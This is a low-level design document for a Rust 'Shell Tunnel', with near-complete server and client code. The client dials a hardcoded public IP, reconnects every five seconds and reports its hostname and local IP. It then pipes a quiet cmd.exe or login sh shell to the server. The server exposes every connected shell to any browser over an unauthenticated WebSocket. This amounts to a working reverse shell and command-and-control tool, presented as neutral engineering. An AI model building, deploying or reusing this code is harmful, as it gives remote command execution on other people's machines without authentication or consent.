# Low-Level Design (LLD) - Shell Tunnel

## 1. Detailed Module Breakdown

### 1.1 Server Module (src/main.rs)

#### 1.1.1 Data Structures

```rust
#[derive(Clone)]
struct AppState {
    client_pool: Arc<Mutex<HashMap<Uuid, (TcpStream, ClientMetadata)>>>,
}
```
- **client_pool**: Thread-safe map storing active client connections
- **Key (Uuid)**: Unique identifier for each client
- **Value Tuple**:
  - `TcpStream`: Connected socket to remote client
  - `ClientMetadata`: Client registration info

```rust
#[derive(Serialize, Deserialize, Clone)]
struct ClientMetadata {
    hostname: String,      // Machine name (COMPUTERNAME or HOSTNAME env var)
    host_ip: String,       // Local IP of client's NIC
    remote_addr: String,   // Server's view of client's remote address (IP:port)
}
```

```rust
#[derive(Serialize, Deserialize, Clone)]
struct ClientInfo {
    id: Uuid,              // Client unique ID
    hostname: String,
    host_ip: String,
    remote_addr: String,
}
```

#### 1.1.2 Initialization (main function)

```rust
#[tokio::main]
async fn main() {
    // 1. Create shared state
    let state = AppState {
        client_pool: Arc::new(Mutex::new(HashMap::new())),
    };

    // 2. Spawn client listener task (port 5000)
    //    - Runs concurrently with HTTP server
    //    - Accepts new client TCP connections
    let client_listener_state = state.clone();
    tokio::spawn(async move {
        listen_for_clients(client_listener_state).await;
    });

    // 3. Build HTTP router with API routes
    let app = Router::new()
        .route("/api/clients", get(get_clients_handler))
        .route("/ws/ssh/:client_id", get(ssh_websocket_handler))
        .fallback_service(...)  // Static file serving
        .with_state(state)
        .layer(CorsLayer::new()...);

    // 4. Start HTTP server on port 3000
    let listener = TcpListener::bind("0.0.0.0:3000").await.unwrap();
    axum::serve(listener, app).await.unwrap();
}
```

**Execution Flow:**
1. Main thread starts Tokio async runtime
2. Spawns background task for client listener
3. Blocks on HTTP server loop (accepts HTTP/WS connections)

#### 1.1.3 Client Listener (listen_for_clients)

```rust
async fn listen_for_clients(state: AppState) {
    // Bind to port 5000 for client registration
    let listener = TcpListener::bind("0.0.0.0:5000").await.unwrap();

    loop {
        // Accept new client connection
        let (stream, addr) = listener.accept().await.unwrap();
        let client_id = Uuid::new_v4();

        // Spawn task per client for registration
        match read_client_registration(stream, addr).await {
            Ok((stream, metadata)) => {
                // Store in pool: client_pool[client_id] = (stream, metadata)
                state.client_pool.lock().await.insert(
                    client_id,
                    (stream, metadata)
                );
            }
            Err(err) => {
                eprintln!("Registration failed: {}", err);
                // Drop stream (connection closes)
            }
        }
    }
}
```

**Key Points:**
- Blocking loop at async level (non-blocking via await)
- One UUID assigned per connection
- Task completes after registration (stream stored in pool)

#### 1.1.4 Registration Parser (read_client_registration)

```rust
async fn read_client_registration(
    stream: TcpStream,
    addr: SocketAddr,
) -> anyhow::Result<(TcpStream, ClientMetadata)> {
    // Create buffered reader from stream
    let mut reader = BufReader::new(stream);
    let mut buffer = Vec::new();

    // Read until newline
    let bytes_read = reader.read_until(b'\n', &mut buffer).await?;
    if bytes_read == 0 {
        anyhow::bail!("client disconnected");
    }

    // Parse JSON
    let raw = String::from_utf8_lossy(&buffer);
    let registration: ClientRegistration = serde_json::from_str(raw.trim_end())?;

    // Create metadata
    let metadata = ClientMetadata {
        hostname: registration.hostname,
        host_ip: registration.host_ip,
        remote_addr: addr.to_string(),  // Server's view of peer address
    };

    // Return stream and metadata
    Ok((reader.into_inner(), metadata))
}
```

**Protocol Handling:**
- Input: `{"hostname":"MACHINE","host_ip":"192.168.1.1"}\n`
- JSON parsing with error recovery
- Extracts peer address from Tokio TcpStream

#### 1.1.5 API Handler: List Clients (get_clients_handler)

```rust
async fn get_clients_handler(
    State(state): State<AppState>
) -> impl IntoResponse {
    let mut clients = Vec::new();

    // Acquire lock on client pool
    let pool = state.client_pool.lock().await;

    // Iterate and build ClientInfo responses
    for (id, (_, metadata)) in pool.iter() {
        clients.push(ClientInfo {
            id: *id,
            hostname: metadata.hostname.clone(),
            host_ip: metadata.host_ip.clone(),
            remote_addr: metadata.remote_addr.clone(),
        });
    }

    (StatusCode::OK, Json(clients))
}
```

**Response Format:**
```json
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": "550e8400-e29b-41d4-a716-446655440000",
    "hostname": "DESKTOP-XYZ",
    "host_ip": "192.168.1.100",
    "remote_addr": "203.0.113.42:52341"
  }
]
```

**Performance:**
- Lock duration: O(n) where n = number of clients
- Acceptable for UI refresh (typically <100ms)

#### 1.1.6 WebSocket Handler (ssh_websocket_handler)

```rust
async fn ssh_websocket_handler(
    ws: WebSocketUpgrade,           // From Axum
    Path(client_id): Path<Uuid>,   // From URL :client_id
    State(state): State<AppState>,  // Injected by Axum
) -> impl IntoResponse {
    // Try to remove client from pool
    if let Some((tcp_stream, _)) = state.client_pool.lock().await.remove(&client_id) {
        // Upgrade HTTP connection to WebSocket
        // Pass TCP stream to proxy function
        ws.on_upgrade(move |socket| {
            proxy_ssh_over_websocket(socket, tcp_stream)
        })
    } else {
        // Client not found in pool
        (StatusCode::NOT_FOUND, "Client not found").into_response()
    }
}
```

**Key Behavior:**
1. **Atomicity**: Remove from pool and upgrade happen together
2. **Ownership**: TCP stream passed to upgrade closure
3. **Error Path**: Returns 404 if client not in pool

#### 1.1.7 Bidirectional Proxy (proxy_ssh_over_websocket)

```rust
async fn proxy_ssh_over_websocket(
    websocket: WebSocket,
    mut tcp_stream: TcpStream
) {
    // Split WebSocket into sender and receiver
    let (mut ws_sender, mut ws_receiver) = websocket.split();

    // Split TCP stream into reader and writer
    let (mut tcp_reader, mut tcp_writer) = tokio::io::split(&mut tcp_stream);

    // Task 1: TCP → WebSocket (shell output to browser)
    let tcp_to_ws = async move {
        let mut buffer = [0; 4096];  // 4KB buffer
        loop {
            match tcp_reader.read(&mut buffer).await {
                Ok(0) => break,           // EOF
                Ok(n) => {
                    // Send shell output as binary WebSocket frame
                    if ws_sender
                        .send(Message::Binary(buffer[..n].to_vec()))
                        .await
                        .is_err() {
                        break;             // Sender error (connection closed)
                    }
                }
                Err(_) => break,          // Read error
            }
        }
    };

    // Task 2: WebSocket → TCP (browser input to shell)
    let ws_to_tcp = async move {
        while let Some(Ok(msg)) = ws_receiver.next().await {
            match msg {
                Message::Binary(data) => {
                    // Write browser input to shell
                    if tcp_writer.write_all(&data).await.is_err() {
                        break;             // Write error
                    }
                }
                Message::Close(_) => break,
                _ => {}                   // Ignore other message types
            }
        }
    };

    // Race both tasks until one completes
    tokio::select! {
        _ = tcp_to_ws => {},
        _ = ws_to_tcp => {},
    }
    // Connection cleanup on scope exit
}
```

**Proxying Details:**
- **Buffer Size**: 4KB (configurable for throughput vs. latency tradeoff)
- **TCP → WS**: Sends binary frames (preserves terminal escape sequences)
- **WS → TCP**: Receives binary frames (preserves CRLF, control chars)
- **Termination**: Either side closing ends session (tokio::select!)

---

### 1.2 Client Module (src/client.rs)

#### 1.2.1 Main Loop (main function)

```rust
#[tokio::main]
async fn main() -> Result<()> {
    let server_addr = "167.86.68.221:5000";

    loop {
        println!("Connecting to reverse proxy server at {}", server_addr);

        // Attempt TCP connection
        match TcpStream::connect(server_addr).await {
            Ok(mut server_stream) => {
                // 1. Send registration JSON
                if let Err(e) = send_client_registration(&mut server_stream).await {
                    eprintln!("Failed to send registration: {}", e);
                    tokio::time::sleep(Duration::from_secs(5)).await;
                    continue;
                }

                // 2. Spawn local shell and proxy traffic
                if let Err(e) = handle_server_connection(server_stream).await {
                    eprintln!("Connection dropped: {}", e);
                }
            }
            Err(e) => {
                // Connection failed; retry after 5 seconds
                eprintln!("Failed to connect: {}. Retrying in 5 seconds.", e);
                tokio::time::sleep(Duration::from_secs(5)).await;
            }
        }
    }
}
```

**Retry Strategy:**
- Exponential backoff: Fixed 5-second delay
- Suitable for stable connections; consider adaptive backoff for production

#### 1.2.2 Connection Handler (handle_server_connection)

```rust
async fn handle_server_connection(server_stream: TcpStream) -> Result<()> {
    println!("Client connected to server, launching local shell.");

    // Spawn local shell process
    let mut shell = spawn_local_shell().await?;

    // Extract stdin/stdout from shell process
    let shell_stdin = shell.stdin.take()
        .expect("Failed to open shell stdin");
    let shell_stdout = shell.stdout.take()
        .expect("Failed to open shell stdout");

    // Proxy bidirectional traffic
    proxy(server_stream, shell_stdin, shell_stdout).await;

    Ok(())
}
```

**Lifecycle:**
1. Spawn shell (platform-specific)
2. Extract I/O handles
3. Enter proxy loop
4. Connection remains until server or shell disconnects

#### 1.2.3 Shell Spawning (spawn_local_shell)

```rust
async fn spawn_local_shell() -> Result<tokio::process::Child> {
    #[cfg(target_os = "windows")]
    let mut command = Command::new("cmd.exe");
    #[cfg(target_os = "windows")]
    {
        command.args(["/Q"]);  // Quiet mode (no copyright banner)
    }

    #[cfg(not(target_os = "windows"))]
    let mut command = Command::new("sh");
    #[cfg(not(target_os = "windows"))]
    {
        command.arg("-l");    // Login shell (read .profile)
    }

    let child = command
        .stdin(Stdio::piped())   // Piped stdin
        .stdout(Stdio::piped())  // Piped stdout
        .stderr(Stdio::piped())  // Piped stderr (discarded in current impl)
        .spawn()?;

    Ok(child)
}
```

**Platform-Specific:**
- **Windows**: `cmd.exe /Q` (no startup banner)
- **Unix**: `sh -l` (login shell with profile sourcing)

#### 1.2.4 Registration Sender (send_client_registration)

```rust
async fn send_client_registration(stream: &mut TcpStream) -> Result<()> {
    #[derive(Serialize)]
    struct ClientRegistration {
        hostname: String,
        host_ip: String,
    }

    // Get hostname from environment
    let hostname = std::env::var("COMPUTERNAME")  // Windows
        .or_else(|_| std::env::var("HOSTNAME"))   // Unix
        .unwrap_or_else(|_| "unknown-host".to_string());

    // Get local IP from socket
    let host_ip = stream
        .local_addr()
        .map(|addr| addr.ip().to_string())
        .unwrap_or_else(|_| "unknown".to_string());

    let registration = ClientRegistration { hostname, host_ip };

    // Serialize to JSON
    let mut payload = serde_json::to_string(&registration)?;
    payload.push('\n');  // Add newline delimiter

    // Send over TCP
    stream.write_all(payload.as_bytes()).await?;

    Ok(())
}
```

**Payload Example:**
```json
{"hostname":"DESKTOP-ABC","host_ip":"192.168.1.5"}
\n
```

#### 1.2.5 Bidirectional Proxy (proxy function)

```rust
async fn proxy(
    mut server: TcpStream,
    mut shell_stdin: ChildStdin,
    mut shell_stdout: ChildStdout
) {
    let server_addr = server
        .peer_addr()
        .unwrap_or_else(|_| "0.0.0.0:0".parse().unwrap());

    // Split server connection
    let (mut server_reader, mut server_writer) = server.split();

    // Task 1: Shell → Server (output)
    let shell_to_server = async {
        let mut buffer = [0; 4096];
        loop {
            match shell_stdout.read(&mut buffer).await {
                Ok(0) => break,           // EOF
                Ok(n) => {
                    if server_writer.write_all(&buffer[..n]).await.is_err() {
                        break;
                    }
                }
                Err(_) => break,
            }
        }
    };

    // Task 2: Server → Shell (input)
    let server_to_shell = async {
        let mut buffer = [0; 4096];
        loop {
            match server_reader.read(&mut buffer).await {
                Ok(0) => break,
                Ok(n) => {
                    if shell_stdin.write_all(&buffer[..n]).await.is_err() {
                        break;
                    }
                }
                Err(_) => break,
            }
        }
    };

    // Race both tasks
    tokio::select! {
        _ = shell_to_server => {},
        _ = server_to_shell => {},
    }
}
```

---

## 2. Data Flow Sequences

### 2.1 Startup Sequence

```
Time  Client                Server
 0    main() ──────────┐
      connect loop     │
                       │
 1    TcpStream::connect("167.86.68.221:5000")
                       │
                       ├──→ listen_for_clients() ── accept()
                       │                            └─ Ok((stream, addr))
                       │
 2    send_client_registration()
      payload: "{"hostname":"PC","host_ip":"192.168.1.5"}\n"
                       │
                       ├──→ read_client_registration()
                       │    read_until('\n')
                       │    serde_json::from_str()
                       │
 3                     client_pool.insert(uuid, (stream, metadata))
                       │
 4    handle_server_connection()
      spawn_local_shell()
      proxy() waiting for data...
                       │
      (Connection ready for proxying)
```

### 2.2 Shell Session Sequence

```
Time  Browser          Server              Client
 0    GET /api/clients ──→ get_clients_handler()
                          client_pool.lock()
                          iterate & serialize
      ←─── [client list]──
 1    GET /ws/ssh/uuid ──→ ssh_websocket_handler()
                          client_pool.remove(uuid)
                          ws.on_upgrade()
 2                        ←─── WebSocket upgraded ───→
                               (tcp_stream now in proxy)
 3    "pwd\r\n" ────→ (Binary WS frame)
                          proxy_ssh_over_websocket()
                          ws_to_tcp task
                          server_writer.write_all()
                          ──→ shell_stdin.write_all()
 4                                          └─ cmd.exe receives "pwd\r\n"
 5                                          shell outputs "C:\Users\...\r\n"
                                            shell_stdout.read()
                                            ←─ tcp_reader
                          tcp_to_ws task
                          ws_sender.send(Binary)
      ←─── (Binary WS frame) ───
 6    Display output
```

---

## 3. Error Handling Flow

### 3.1 Client Registration Errors

```
read_client_registration() →
  ├─ read_until('\n') → Err (Read error)
  │  └─ Err: Connection dropped before registration
  │
  ├─ utf8_lossy() → (always succeeds; lossy conversion)
  │
  ├─ serde_json::from_str() → Err (Invalid JSON)
  │  └─ Err: Deserialization error
  │
  └─ Ok: Return (stream, metadata)

Result → anyhow::Result
  ├─ Err → eprintln!() + drop stream (connection closes)
  └─ Ok → Insert to client_pool
```

### 3.2 Proxy Errors

```
proxy_ssh_over_websocket() →
  ├─ tcp_reader.read() → Err
  │  └─ Break shell_to_server task
  │
  ├─ tcp_reader.read() → Ok(0)  (EOF)
  │  └─ Break shell_to_server task
  │
  ├─ ws_sender.send() → Err
  │  └─ Break tcp_to_server task
  │
  └─ tokio::select! → First task to break wins
     └─ Drop both sockets/streams → Connection cleanup
```

---

## 4. Concurrency Primitives

| Primitive | Used For | Thread-Safety |
|-----------|----------|---------------|
| `Arc<Mutex<HashMap<...>>>` | Client pool | Yes (Async-safe) |
| `tokio::spawn()` | Concurrent tasks | Yes (Tokio managed) |
| `tokio::select!` | Race conditions | Yes (Async-safe) |
| `TcpStream::split()` | Bidirectional I/O | Yes (Non-overlapping) |
| `Message::Binary` | WebSocket frames | Yes (Owned data) |

---

## 5. Buffer Management

| Buffer Type | Size | Allocations | Lifetime |
|-------------|------|-------------|----------|
| TCP → WS | 4096 bytes (stack) | Once per read loop | Loop iteration |
| WS → TCP | 4096 bytes (stack) | Once per read loop | Loop iteration |
| Registration | Dynamic (heap) | Once per client | Until parsed |
| Client pool values | ~200 bytes | Once per client | Until session ends |

---

## 6. Platform-Specific Implementation

### 6.1 Shell Commands

**Windows (cmd.exe /Q):**
- Removes startup copyright banner
- Single-threaded shell process
- CRLF line endings

**Unix (sh -l):**
- Login shell (sources ~/.profile)
- Supports job control
- LF line endings

### 6.2 Environment Variables

| Variable | Windows | Unix |
|----------|---------|------|
| Hostname | `COMPUTERNAME` | `HOSTNAME` |
| Shell | `cmd.exe` | `sh` |
| Line Ending | `\r\n` | `\n` |

---

## 7. Performance Optimization Points

| Area | Current | Optimization |
|------|---------|--------------|
| Buffer Size | 4KB fixed | Dynamic sizing (SACK-aware) |
| Reconnect | 5s fixed | Exponential backoff |
| Client Lookup | O(1) HashMap | Maintain as-is |
| Poll Frequency | Event-driven | Already optimal |
| Memory | No limits | Add configurable caps |
| Timeouts | None | Add configurable read/write timeouts |

---

## 8. Future Enhancement Points

- [ ] Implement graceful shutdown with signal handling
- [ ] Add configurable retry strategies (backoff, max attempts)
- [ ] Implement connection pooling for high-throughput scenarios
- [ ] Add metrics/observability hooks
- [ ] Support custom shell executables
- [ ] Implement session recording to disk
- [ ] Add compression for bandwidth optimization
